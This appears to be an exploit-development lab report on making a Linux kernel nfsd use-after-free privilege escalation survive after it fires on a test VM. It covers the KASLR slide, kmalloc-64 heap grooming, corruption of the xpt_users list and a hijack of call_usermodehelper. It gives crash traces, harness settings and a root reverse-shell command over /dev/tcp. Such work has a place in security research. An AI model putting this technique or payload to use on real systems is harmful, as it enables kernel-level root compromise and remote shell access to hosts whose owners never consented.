# TF-2 / S3 — post-trigger stability (remote-only mode)

Instance inst-4, snapshot `base`, 1 vCPU, guest nfsd `10.0.3.50:2049`.
Trigger = `close(X)` (the proven `svc_xpt_user` → `call_usermodehelper_exec_work`
chain). All runs: `TF_HARNESS=tf2_s3_harness.py TF_INST=4 TF_RESTORE=1`.

**The slide of this snapshot is `0x22200000`, not `0x3ac00000`.** Measured with
`TF_SLIDE_FORCE=truth TF_KC=1` (`slide_forced … truth=0x22200000`, s3a2). With
`0x3ac00000` the callback pointer is wrong and the trigger page-faults
(`BUG: unable to handle page fault for address ffffffffbbc9cdc0`, s3a1).

## 1. Reproduction of the wedge (before)

| run | config | shell | proof | ssh lifetime |
|-----|--------|-------|-------|--------------|
| s3a2 | harness unchanged, `TF_KC=1`, slide=truth | accepted, root prompt, `uid0=False` (harness marker bug, §5) | `uid=0 CapEff=000001ffffffffff` @0.103 s | alive at +6 min (3 oopses) |
| s3a4 | harness unchanged, KC off, slide forced | accepted, `uid0=True` @0.12 s | uid=0/0.123 s | alive ≤80 s, **DEAD at t=82 s** |

Three oopses, all inside 0.45 s of the trigger (s3a4 = s3a2, same trace):

1. `+0.26 s` `BUG: kernel NULL pointer dereference` `RIP strlen+0x0` ←
   `getname_kernel` ← `kernel_execve` ← `call_usermodehelper_exec_async`
   (PID nfsd). This is the **re-entry**: `call_xpt_users()` calls our entry a
   second time after the reverse shell exits, and the sub_info at `u` is no
   longer valid.
2. `+0.9 s` `list_del corruption. prev->next should be ffff93c1d4d01180, but
   was 0000000200000000` → `kernel BUG at lib/list_debug.c:59`,
   `nfsd4_conn_lost+0x40` ← `svc_delete_xprt` ← `svc_recv` (PID 748 nfsd).
3. `+1.4 s` page fault `0x34100` in `native_queued_spin_lock_slowpath` ←
   `complete` ← `svc_delete_xprt` (a thread spinning on a lock the dead
   thread held).

## 2. Which object/list crashes (evidence)

* s3a2 kcore: `P=0xffff93c1c33e60c0`, `cn_xprt(xp)=0xffff93c1d4dcb000`,
  `*(xp+0x1e0) = P+0x18` (`head_is_u=true`), `cn_session=0xffff93c1c3ace180`,
  and `u.list.next == u.list.prev == xp+0x1e0` at registration (a real conn's
  `register_xpt_user()`; our payload then overwrites both with `A+0x18`).
* The list_del BUG's entry is **not P**: `0xffff93c1d4d01180`. Its `prev` is P,
  and `prev->next` is our payload word `0x0000000200000000`
  (`ngroups=2` in bytes 4..8 of chunk A). That entry is the **sibling conn C0**
  created by `CREATE_SESSION` on the harness control transport: `nfsd4_init_conn`
  does `list_add` at the head of `ses->se_conns`, so after P is added C0.prev = P;
  `nfsd4_conn_lost(C0)` then deletes C0 with a payload neighbour → BUG.
  It is triggered by the harness **process exit** closing `ch.cn` (s3a2: +0.9 s;
  s3a7 lingers 100 s and the BUG appears exactly at the exit, +100 s).
  Confirms `nfsd4_conn_lost()` = `list_del(&c->cn_persession)` then `free_conn`
  (`model_d1final.py:413`).
* The `strlen(NULL)` oops is the `call_xpt_users()` **re-entry** (`head->next`
  is still `u` because our `u.list` is self-linked and `list_del_init()` cannot
  unlink it). It fires as soon as the UMH_WAIT_PROC helper returns (shell exit).

## 3. Mitigations, each measured

**(a)/(b)/(b2)/(b3) = drain after the conn allocation + keep the sockets + hold
the shell + linger 100 s** — `s3a7`:
`TF_S3_DRAIN_AFTER=1.5 TF_S3_NO_CLOSE=1 TF_S3_HOLD_SHELL=1 TF_S3_LINGER=100`
→ trigger OK (0.106 s, proof uid=0, shell `uid0=True`), **ssh alive for the
whole 75 s poll** (baseline died at 82 s), but two oopses remain:
`+90 s` `kernel BUG at mm/slub.c:305` in `__slab_free+0x21b` ← `kfree` ←
`__free_client` ← `__destroy_client` ← `nfs4_process_client_reaplist` ←
`laundromat_main` (a reaped client kfree's a 64-byte chunk we recycled:
`object=0xffff93c1d0ee4180`), and `+100 s` the same `nfsd4_conn_lost` list_del
BUG (entry `0xffff93c1d0edc480`) at the harness exit. The held shell had stopped
answering by +100 s. Verdict: box lives ≥75 s, not indefinitely, and the BUG is
only *postponed*.

**(a) placed after `conn_at_P` is wrong** — s3a5: a 2 s drain between
`alloc_conn` and `name_S` lets other kernel activity take `P+0x40`; the spill
chunk is not ours, `call_usermodehelper_exec_async` gets `path=NULL` and the
box enters a `strlen(NULL)` oops storm (512 oopses, oops #281…). Drain must
come **after** `name_S` (`tf2_s3_harness.py:2093`).

**(c) control session's conn on its own transport** — needs the *early* form.
`s3a8` closed it right after the conn at P existed (`after_conn`): the close
re-shuffles the kmalloc-64 freelist between `kfree(P)` and `name_A`, and
`post_gate` failed (`A_at_P=false`, run aborted before the trigger — negative
result, not viable). `s3a9` (`TF_S3_CTRLX=early`, close 2 s before the frees,
`TF_S3_CTRL_DRAIN=2`) is clean: `conn_at_P` ok, `post_gate` ok.

**(c)+(b3, payload never returns)** — `s3a9` final config:
```
TF_S3_CTRLX=early TF_S3_CTRL_DRAIN=2 TF_PAYLOAD=shell TF_SHELL_PORT=44666 \
TF_CMD_SH='( setsid /bin/bash -c "exec /bin/bash -i >& /dev/tcp/127.0.0.1/44666 0>&1" >/dev/null 2>&1 & ); sleep 100000'
```
The one-shot `/tmp/tf_cmd` starts the reverse root shell in the background and
then sleeps forever, so `call_usermodehelper_exec_exec_work(UMH_WAIT_PROC)`
never returns → `call_xpt_users()` never re-enters → no `strlen(NULL)` storm,
and the harness is free to exit.
Measured: proof `uid=0 CapEff=000001ffffffffff` at **0.203 s**; shell accepted,
`uid0=True` (`ROOT SHELL OK`); **ssh answered for the whole 120 s poll and the
box was still up ~3 min later** (uptime 4 min, load 0.19, no BUG/Oops in dmesg).
No `nfsd4_conn_lost` BUG, no slab BUG, no strlen storm in the window.

**Remaining oops (honest):** one GPF at +0.2 s, and only that one:
```
general protection fault, probably for non-canonical address 0x41de23be4a1a9209
RIP __list_del_entry_valid+0x3f   RBP/RDI = 0xffff93c1d2c6fb18 (= P+0x18)
entry->next = 0x41de23be4a1a9209   entry->prev = 0xffff93c1d2d131e0 (= xp+0x1e0)
svc_delete_xprt+0xf1 <- svc_recv <- nfsd (PID 749)
```
i.e. a **second** `call_xpt_users()` on X: because `u.list` is self-linked the
xprt's `xpt_users` head still points at `P+0x18`, and by then that chunk no
longer holds our entry (`prev` is still `xp+0x1e0`, `next` is garbage). It is
survivable (the box lives on) but it is the same structural defect: to remove
it, chunk A must carry `u.list.next = u.list.prev = xpt+0x1e0` — the xprt
address is **not derivable from the wire** (`cn_xprt` at `P+0x10` must be
overwritten by the name), so with this layout the entry can never be unlinked
from the head. A leak of `xpt` (one pointer, e.g. from a future kcore-assisted
or reuse-based trick) is the prerequisite for a fully clean teardown.

## 4. Exact changes (all in `experiments/tf2_s3_harness.py`, env-gated)

* `:1674` `SHELL_PROBE`: marker assembled at echo time (`__TF2_SHE''LL_OK__`).
  Without it an interactive bash echoes the probe line, the harness matches the
  marker in the echo and scores a working root shell as `uid0=False` (s3a2).
* `:575` `conn_control(ch, cli=None, tag)` — runs EXCHANGE_ID/CREATE_SESSION on
  a caller-supplied `Client` (the dedicated transport).
* `:2004-2021` `TF_S3_CTRLX=early|after_conn` + `TF_S3_CTRL_DRAIN` — the
  `CREATE_SESSION` conn lives on its own transport; `early` closes it (and
  drains) before the vA/vB/vC frees → `ses->se_conns` is `[P]` only, so
  `nfsd4_conn_lost(C0)` can no longer `list_del` a conn whose neighbour is the
  payload.
* `:2091` `TF_S3_DRAIN_AFTER` — sleep **after** `name_S` took `P+0x40`, with the
  conn at P still valid (drains the cb_update walk).
* `:2135-2180` `TF_S3_NO_CLOSE`, `TF_S3_HOLD_SHELL`, `TF_S3_LINGER`,
  `TF_S3_PROBE_EVERY` — keep transports/shell open, re-probe the held shell
  every N s and record `s3_shell_t`.
* `:1400` `s3_lists()` — kcore dump of `ses->se_conns` and `xp+0x1e0`
  (`rec("s3_lists")`), the evidence in §2.
* No payload file was modified: the never-returning helper is installed through
  the attacker-writable `/tmp/tf_cmd` (`TF_CMD_SH`), which the existing
  `experiments/tf2_payload.sh` already runs as root.

## 5. Honest limits

* Success metric met by the s3a9 config: **≥120 s of ssh** (measured; box still
  up at ~3 min) and a shell that answers `id` as `uid=0 /
  CapEff=000001ffffffffff`. One GPF remains (§3).
* The laundromat/client-reaper `mm/slub.c:305` BUG still exists in principle:
  our payload chunks are still owned by live clients, and a reaped client
  `kfree()`s a chunk whose freepointer we overwrote. It fired at +90 s in s3a7
  (no CTRLX, harness alive) and **did not** fire within 120 s in s3a9 — I did
  not prove it is gone, only that the box survived the measured window.
* `TF_S3_CTRLX=after_conn` is not usable (post_gate miss).
* The event timings above are guest dmesg timestamps of single runs; n=1 per
  configuration except the two baselines (s3a2/s3a4, same three oopses).
